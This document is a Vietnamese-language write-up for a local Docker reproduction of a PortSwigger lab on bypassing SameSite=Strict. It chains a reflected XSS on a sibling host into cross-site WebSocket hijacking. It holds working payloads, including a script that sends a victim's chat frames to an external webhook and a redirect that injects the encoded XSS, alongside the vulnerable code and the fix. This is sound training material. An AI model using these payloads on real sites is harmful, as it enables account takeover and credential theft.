# Lab: SameSite Strict bypass via sibling domain

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện dạng white-box (Python/aiohttp + Docker)
>
> **Định dạng ID phòng lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** đăng nhập vào **tài khoản của nạn nhân** bằng cách thực hiện một cuộc tấn công cross-site WebSocket hijacking (CSWSH) nhằm trích xuất (exfiltrate) lịch sử chat của nạn nhân — lịch sử này chứa thông tin đăng nhập của nạn nhân dưới dạng văn bản thuần.
> **Điều kiện tiên quyết:** hiểu về [lỗ hổng WebSocket](https://portswigger.net/web-security/websockets).

Một bản tái hiện thực hành dạng white-box: thay vì bấm thử theo kiểu black-box, bạn đọc chính xác mã nguồn khiến phòng lab này giải được, lần theo luồng dữ liệu qua **hai host trong cùng một site**, chuỗi (chain) một reflected XSS thành CSWSH, và tái tạo lời giải chính thức trên chính các container của bạn.

---

## 1. TL;DR — chạy thử

```bash
docker compose up --build
```

Vì SameSite được định nghĩa theo *site* (scheme + registrable domain – tên miền đăng ký được), phòng lab này cần **hai host dùng chung một registrable domain** cộng thêm **một host cross-site**. Lab dùng DNS wildcard công cộng **`lvh.me`** (giải `*.lvh.me` → `127.0.0.1`), nên không cần chỉnh sửa file `hosts`:

| Dịch vụ | URL | Chạy gì |
|---|---|---|
| `lab` (main + cms) | http://academy.lvh.me:3100 · http://cms-academy.lvh.me:3100 | Server **dễ bị tấn công** (`server.py`) — hãy tấn công các host này |
| `lab-secure` (main + cms) | http://academy.lvh.me:3101 · http://cms-academy.lvh.me:3101 | Server **đã vá** (`secure_server.py`) — dùng để so sánh |
| `exploit-server` | http://localhost:8890 | Hạ tầng kẻ tấn công: trình soạn exploit (exploit editor) + `/exploit`. Dữ liệu trích xuất được gửi về **webhook ngoài của bạn** (dán URL vào ô trên editor) hoặc `/logs` tích hợp sẵn |

Không có Docker? `pip install -r requirements.txt`, rồi `python server.py` (kiểu Node; Python ≥ 3.11).

```bash
# Rebuild after editing code
docker compose up --build -d
# The victim's password is generated at startup. Fix it for reproducible tests:
VICTIM_PASSWORD=test123 docker compose up --build
```

> **Hai host, một cổng, một tiến trình.** `academy.lvh.me` và `cms-academy.lvh.me` dùng chung registrable domain **`lvh.me`**, nên chúng thuộc **cùng một site**. Server định tuyến chúng theo header `Host` (`is_cms_host()` trong `lab_common.py`). `localhost:8890` là một host/site *khác* — nó mô phỏng exploit server của PortSwigger.
>
> **Luôn dùng các hostname chuẩn (canonical).** Server chuyển hướng mọi host không thuộc `*.lvh.me` (ví dụ `localhost:3100`) về `academy.lvh.me` — nếu không, exploit server tại `localhost:8890` bỗng nhiên trở thành *cùng site* với ứng dụng chính và bài học SameSite sẽ âm thầm sụp đổ.
>
> **Cổng bị chiếm?** Các cổng host đều có thể cấu hình: `LAB_HTTP_PORT`, `LAB_SECURE_PORT`, `EXPLOIT_PORT` (mặc định `3100`/`3101`/`8890`). Ví dụ:
> `LAB_HTTP_PORT=3200 LAB_SECURE_PORT=3201 EXPLOIT_PORT=8891 docker compose up -d` rồi mở `academy.lvh.me:3200`.

---

## 2. Thử thách

Ứng dụng có tính năng **chat trực tiếp (live chat)** mà bắt tay WebSocket (handshake) của nó **không mang token bất định (unpredictable token) nào** (không có bảo vệ CSRF/CSWSH), và cookie phiên của nó là **`SameSite=Strict`**. Cookie Strict không bao giờ được gửi trên các yêu cầu **cross-site** — vì vậy một cuộc tấn công CSWSH từ một origin thù địch chỉ nhận được một phiên ẩn danh hoàn toàn mới với lịch sử trống rỗng, vô dụng.

Nhưng có một host thứ hai trong **cùng site**: `cms-academy.lvh.me` có một lỗ hổng **reflected XSS**. Vì "cùng site" được quyết định bởi *registrable domain*, một script chạy trên sibling host (host anh em) vẫn được coi là **same-site** — nên cookie Strict **được** gửi kèm trên bắt tay WebSocket mà script đó mở. XSS trở thành bệ phóng để vượt qua SameSite.

Nạn nhân (`carlos`) đã chat với bộ phận hỗ trợ và dán mật khẩu của mình vào biên bản trò chuyện. Bạn phải:

1. Tìm sibling domain (một header CORS bị lộ sẽ tiết lộ nó).
2. Dùng reflected XSS của host đó để mở một WebSocket same-site tới `/chat` trong phiên đang giữ cookie của nạn nhân.
3. Trích xuất lịch sử chat của nạn nhân → khôi phục mật khẩu của `carlos`.
4. Đăng nhập với tư cách `carlos`.

---

## 3. Lời giải từng bước (mô phỏng lời giải chính thức, trên các host cục bộ)

### Bước 1 — nghiên cứu tính năng live chat

Mở **http://academy.lvh.me:3100/chat** và gửi vài tin nhắn (client chat chính là `chat.js` *thật* của academy, được phục vụ tại `/resources/js/chat.js` — nó mở WebSocket, gửi `READY`, hiển thị các frame, gửi các tin nhắn vừa gõ). Trong Burp (hoặc DevTools) hãy quan sát bắt tay WebSocket — nó chỉ là một `GET /chat` trần **không có token**. Tải lại trang và xem client gửi **`READY`**, khiến server trả về toàn bộ lịch sử chat.

![Bước 1 - trang live chat](evidence/step-1-chat.png)

### Bước 2 — xác nhận CSWSH và xem SameSite chặn phiên bản cross-site

PoC cho CSWSH (mở trình soạn exploit server tại **http://localhost:8890**, bấm **View exploit**). Trỏ mục tiêu của `fetch` đến **công cụ webhook ngoài của bạn** (webhook.site / Pipedream / Burp Collaborator `oastify.com`) — không cần cấu hình gì, chỉ cần dán URL của bạn vào ô **"Exfil target"** trên trang editor (hoặc sửa trực tiếp script trong textarea):

```html
<script>
    var ws = new WebSocket('ws://academy.lvh.me:3100/chat');
    ws.onopen = function() { ws.send("READY"); };
    ws.onmessage = function(event) {
        fetch('https://YOUR-WEBHOOK-TOKEN.webhook.site', {method: 'POST', mode: 'no-cors', body: event.data});
    };
</script>
```

> Không muốn đụng đến webhook nào? Vậy thì không cần làm gì cả: payload mặc định gửi tới bộ thu (collector) tích hợp sẵn của exploit server và bạn chỉ cần poll **http://localhost:8890/logs**.

Đầu tiên, gieo phiên của nạn nhân (thay cho trình duyệt nạn nhân thật — xem §10):

**http://academy.lvh.me:3100/simulate-victim** → đặt cookie `SameSite=Strict` của nạn nhân cho `academy.lvh.me`.

Giờ tải exploit. Nó mở một WS từ origin **cross-site** `localhost:8890`, nên cookie Strict bị **loại bỏ (dropped)** → server tạo một phiên ẩn danh hoàn toàn mới. Poll webhook của bạn: bạn chỉ nhận được frame `CONNECTED` — **không có thông tin đăng nhập nào**. Đây là SameSite đang làm đúng việc của nó.

![Bước 2 - trình soạn exploit server (origin cross-site)](evidence/step-2-exploit-server.png)

> Quan sát bắt tay trong Burp: **cookie phiên bị thiếu** trên yêu cầu đến từ `localhost:8890`, đúng như mô tả của lab chính thức cho lần thử từ exploit server.

### Bước 3 — tìm sibling domain

Các phản hồi cho yêu cầu **script / image / css** mang một header CORS làm lộ sibling host:

```
GET /resources/css/labs.css  →  Access-Control-Allow-Origin: http://cms-academy.lvh.me:3100
```

### Bước 4 — xác nhận reflected XSS trên CMS

Truy cập **http://cms-academy.lvh.me:3100/login**, gửi một username bất kỳ, và thấy nó được phản chiếu nguyên vẹn trong *"Invalid username: …"*. Form này **không có token CSRF** và hoạt động cả trên **GET** nữa (Burp: *Change request method*). Tiêm vào:

```
GET /login?username=<script>alert(1)</script>&password=x
```

→ `alert(1)` kích hoạt. Đây chính là primitive XSS same-site.

![Bước 4 - CMS phản chiếu username nguyên vẹn (XSS)](evidence/step-3-cms-xss.png)

Sự phản chiếu, như server nhìn thấy ([bằng chứng thô](evidence/raw-cms-xss.txt)):

### Bước 5 — vượt qua SameSite: CSWSH được phóng từ sibling

Mã hóa URL (URL-encode) script CSWSH ở Bước 2, rồi kích hoạt XSS của CMS với nó làm tham số `username` — hoặc trực tiếp trên thanh địa chỉ, hoặc (trung thực với lab gốc) bọc nó trong một trang của exploit server:

```html
<script>
    document.location = "http://cms-academy.lvh.me:3100/login?username=<URL-ENCODED-CSWSH-SCRIPT>&password=x";
</script>
```

Vì điều hướng đáp xuống `cms-academy.lvh.me` (một host **same-site**), WebSocket mà nó mở tới `ws://academy.lvh.me:3100/chat` **có kèm cookie Strict của nạn nhân**. `READY` lúc này trả về **lịch sử chat của nạn nhân**, bao gồm frame:

```json
{"user": "You", "content": "No problem, my password is <PASSWORD>"}
```

### Bước 6 — khôi phục thông tin đăng nhập và đăng nhập

Poll **webhook ngoài** của bạn và copy mật khẩu. Vào **http://academy.lvh.me:3100/login**, gửi `carlos` + mật khẩu đánh cắp được (kèm token CSRF từ form), và banner xanh **"Congratulations, you solved the lab!"** sẽ xuất hiện.

![Bước 6 - đã đăng nhập với tư cách carlos, banner giải lab thành công](evidence/step-4-solved.png)

---

## 4. White-box: mã nguồn dễ bị tấn công trông như thế nào

Mọi thứ nằm trong [`lab_common.py`](lab_common.py). Hai thứ khiến chuỗi tấn công khả thi:

**① Reflected XSS trên CMS** (`cms_login`, `secure=False`):

```python
elif username and password:
    reflected = escape_html(username) if secure else username   # ← RAW when vulnerable
    error = "Invalid username: " + reflected
```

Username được nội suy vào `<p>Invalid username: {username}</p>` **không qua bất kỳ mã hóa đầu ra (output encoding) nào** — đây chính là sink XSS.

**② Cookie phiên là `SameSite=Strict`** (`attach_session_cookie`):

```python
resp.set_cookie("session", sid, httponly=True, samesite="Strict", max_age=3600)
```

**③ Bắt tay WS không có token** (`chat_ws`) — nó xác thực hoàn toàn bằng cookie phiên, nên bất kỳ ai khiến trình duyệt nạn nhân mở một WS same-site đều có thể đọc lịch sử qua `READY`.

**Luồng dữ liệu của cuộc tấn công:**

```
attacker (localhost:8890, CROSS-SITE)
   │  document.location = cms-academy.lvh.me:3100/login?username=<CSWSH>&password=x
   ▼
cms /login  →  <p>Invalid username: <script>…ws to academy…</script></p>   (XSS runs)
   │   (browser still holds victim cookie for academy.lvh.me)
   ▼
new WebSocket('ws://academy.lvh.me:3100/chat')
   │   same-site ⇒ SameSite=Strict cookie ATTACHED   ← the bypass
   ▼
ws.send("READY")
   ▼
server streams victim chat history (incl. password)
   ▼
onmessage → fetch('https://YOUR-WEBHOOK.webhook.site', {mode:'no-cors', body: event.data})
   ▼
external webhook (Collaborator) → password → login as carlos → solved
```

Vì sao lần thử *cross-site* thất bại: từ `localhost:8890`, bắt tay WS tới `academy.lvh.me` là **cross-site** → cookie Strict **không** được đính kèm → server tạo một **phiên khách ẩn danh** với lịch sử trống rỗng.

---

## 5. Đào sâu SameSite (các khái niệm đằng sau phòng lab)

1. **Site ≠ Origin.** Một *origin* là `scheme + host + port`. Một *site* (theo SameSite) là `scheme + registrable domain` (eTLD+1). Cổng (port) bị bỏ qua. `academy.lvh.me` và `cms-academy.lvh.me` là các *origin* khác nhau nhưng **cùng một site**.
2. **`SameSite=Strict`** chỉ gửi cookie trên các yêu cầu **same-site** — không bao giờ gửi cross-site. Đây là thiết lập SameSite mạnh nhất, vậy mà nó **vô dụng** nếu kẻ tấn công đã có thể chạy script trên *bất kỳ host same-site nào*.
3. **SameSite là một "bến đỗ an toàn" (safe harbour), không phải ranh giới danh tính.** Bất cứ thứ gì bạn tin tưởng là "cùng site" (một subdomain anh em, một CDN, một host staging) đều thực chất nằm trong bề mặt đáng tin cậy. Chỉ cần một XSS ở bất kỳ đâu trong site là SameSite bị vô hiệu hóa cho toàn bộ site.
4. **WebSockets + cookies = CSWSH.** Một bắt tay WS chỉ là một yêu cầu tài nguyên con (subresource request) kèm cookie. Không có token kiểu CSRF trong bắt tay + cookie được đính kèm = cross-site WebSocket hijacking.
5. **Schemeful same-site:** phiên bản `http` và `https` của cùng một host là *cross-site*. Phòng lab của chúng ta dùng `http` xuyên suốt để scheme không can thiệp vào phần trình diễn.

---

## 6. Xác minh không cần trình duyệt

```bash
# 1) Session cookie is SameSite=Strict
curl -sI 'http://academy.lvh.me:3100/' | grep -i set-cookie
# session=…; HttpOnly; Path=/; SameSite=Strict

# 2) The sibling domain is leaked via CORS on a static resource
curl -sI 'http://academy.lvh.me:3100/resources/css/labs.css' | grep -i access-control
# Access-Control-Allow-Origin: http://cms-academy.lvh.me:3100

# 3) The CMS reflects the username RAW (XSS)
curl -s 'http://cms-academy.lvh.me:3100/login?username=%3Cscript%3Ealert(1)%3C%2Fscript%3E&password=x'
# <p>Invalid username: <script>alert(1)</script></p>

# 4) Main /login is CSRF-protected (faithful to the real lab)
curl -s -X POST -d 'username=x&password=y' 'http://academy.lvh.me:3100/login'
# "Missing parameter 'csrf'"
```

Các bước WebSocket cần một WebSocket client. Một kiểm tra nhanh bằng Python cho thấy WS **same-site** có kèm cookie nạn nhân trả về thông tin đăng nhập, trong khi WS **không cookie (cross-site)** chỉ trả về `CONNECTED`:

```python
# pip install aiohttp
import asyncio
from aiohttp import ClientSession, WSMsgType

async def probe(cookie):
    hdrs = {"Host": "academy.lvh.me:3100", "Origin": "http://cms-academy.lvh.me:3100"}
    if cookie: hdrs["Cookie"] = cookie
    async with ClientSession() as s:
        async with s.ws_connect("ws://127.0.0.1:3100/chat", headers=hdrs) as ws:
            await ws.send_str("READY")
            out = []
            try:
                while True:
                    m = await asyncio.wait_for(ws.receive(), 2)
                    if m.type == WSMsgType.TEXT: out.append(m.data)
                    else: break
            except asyncio.TimeoutError: pass
            return out

async def main():
    same = await probe("session=victim-academy")   # same-site: cookie attached
    cross = await probe(None)                       # cross-site: cookie dropped
    print("same-site  →", same)                     # includes the password frame
    print("cross-site →", cross)                    # only the CONNECTED frame

asyncio.run(main())
```

---

## 7. Cách khắc phục ([`secure_server.py`](secure_server.py))

Nguyên nhân gốc duy nhất tạo điều kiện cho việc vượt qua là **reflected XSS trên sibling same-site**. Bản đã vá áp dụng đúng một thay đổi, ánh xạ lên đúng dòng dễ bị tấn công:

```python
reflected = escape_html(username) if secure else username   # ← now ALWAYS encoded
```

Có thể quan sát được:

| Đầu vào tấn công | Dễ bị tấn công (3000) | Đã vá (3001) |
|---|---|---|
| `?username=<script>alert(1)</script>&password=x` trên CMS | phản chiếu nguyên vẹn, **XSS kích hoạt** | phản chiếu thành `&lt;script&gt;…&lt;/script&gt;`, vô hại |
| CSWSH từ `localhost:8890` | không cookie → lịch sử trống | không cookie → lịch sử trống (không đổi) |
| CSWSH từ XSS của sibling | **cookie được đính kèm → lịch sử nạn nhân bị lộ** | không có XSS để khởi phát → **không rò rỉ** |

Phòng thủ theo chiều sâu (defence in depth) đạt chuẩn production cho lớp lỗi này còn đi xa hơn:

- **Vá XSS ở mọi nơi** (mã hóa đầu ra toàn bộ input của người dùng) — biện pháp chính.
- **Đừng đặt các ứng dụng không đáng tin cậy trên cùng registrable domain** với ứng dụng mang xác thực của bạn. Một CMS nên là một *site* riêng (hoặc dùng một cookie domain riêng / cookie `__Host-` có phạm vi vào một subdomain).
- **Thêm token kiểu CSRF vào bắt tay WebSocket** (và kiểm tra header `Origin`) để chặn CSWSH bất kể SameSite.
- Ưu tiên `SameSite=Lax` làm mặc định thực dụng, nhưng hiểu rằng nó vẫn có thể bị vượt qua bởi các subdomain same-site — nó *không phải* vật thay thế cho việc vá XSS.

---

## 8. Danh sách kiểm tra học tập

- [ ] Giải thích sự khác biệt giữa *origin* và *site*, và vì sao hai host thuộc cùng một site.
- [ ] Giải thích vì sao `SameSite=Strict` vô dụng khi bất kỳ host same-site nào có XSS.
- [ ] Giải thích vì sao một CSWSH từ origin cross-site chỉ nhận được lịch sử trống (không cookie → phiên ẩn danh mới).
- [ ] Giải thích vì sao cùng một CSWSH nhưng phóng từ sibling domain lại nhận được toàn bộ lịch sử của nạn nhân.
- [ ] Giải thích cách header `Access-Control-Allow-Origin` làm lộ sibling domain.
- [ ] Tái tạo toàn bộ chuỗi tấn công với `academy.lvh.me:3100` và đọc mật khẩu từ webhook ngoài của bạn.

---

## 9. Ghi chú minh bạch (honesty notes)

- **`/simulate-victim` là một endpoint hỗ trợ (helper), không phải lỗ hổng.** Trong lab thật, nạn nhân là một *trình duyệt riêng biệt* (bot của PortSwigger) giữ cookie của nạn nhân. Một lab cục bộ chỉ có một trình duyệt không thể chạy trình duyệt thứ hai, nên endpoint này gieo cookie phiên `SameSite=Strict` của nạn nhân vào trình duyệt **của bạn** để thay cho trình duyệt nạn nhân. Phần nội dung giáo dục — *quan sát cookie được đính kèm trên yêu cầu same-site và bị loại bỏ trên yêu cầu cross-site* — được giữ nguyên vẹn.
- **Giải lab vẫn cần mật khẩu đánh cắp được.** Chỉ giữ cookie phiên của nạn nhân **không** giải được lab; server chỉ đánh dấu đã giải khi bạn gửi `carlos` + mật khẩu (khôi phục từ quá trình trích xuất) tại `/login` chính.
- **`lvh.me` / `localhost` cần DNS internet.** `lvh.me` là một DNS wildcard công cộng (→ `127.0.0.1`); nếu bạn ngoại tuyến, hãy thêm `academy.lvh.me` và `cms-academy.lvh.me` → `127.0.0.1` vào file `hosts` của bạn.

---

## 10. Tái tạo luồng chính thức từ đầu đến cuối (bản đồ nhanh)

> **Không cần cấu hình nào.** Chạy `docker compose up` nguyên trạng. Để dùng
> webhook ngoài, chỉ cần dán URL của bạn vào ô **"Exfil target"** trên trình
> soạn exploit (http://localhost:8890). Để dùng bộ thu tích hợp sẵn,
> không cần thay đổi gì và poll http://localhost:8890/logs.

```
1. http://academy.lvh.me:3100/simulate-victim        → plant victim Strict cookie
2. http://localhost:8890/exploit                     → cross-site CSWSH → empty history (SameSite blocks)
3. GET /resources/css/labs.css on main               → ACAO leaks cms-academy.lvh.me
4. cms /login?username=<script>alert(1)</script>...  → XSS confirmed
5. cms /login?username=<URL-ENCODED-CSWSH>&password=x → same-site CSWSH → victim history + password
6. poll YOUR-WEBHOOK (or /logs)                      → read password
7. http://academy.lvh.me:3100/login  (carlos + password) → solved banner
```

---

*Bản tái hiện white-box cho [bộ sưu tập write-up PortSwigger Labs](../../../README.md). Nguồn: PortSwigger Web Security Academy — [SameSite Strict bypass via sibling domain](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-sibling-domain).*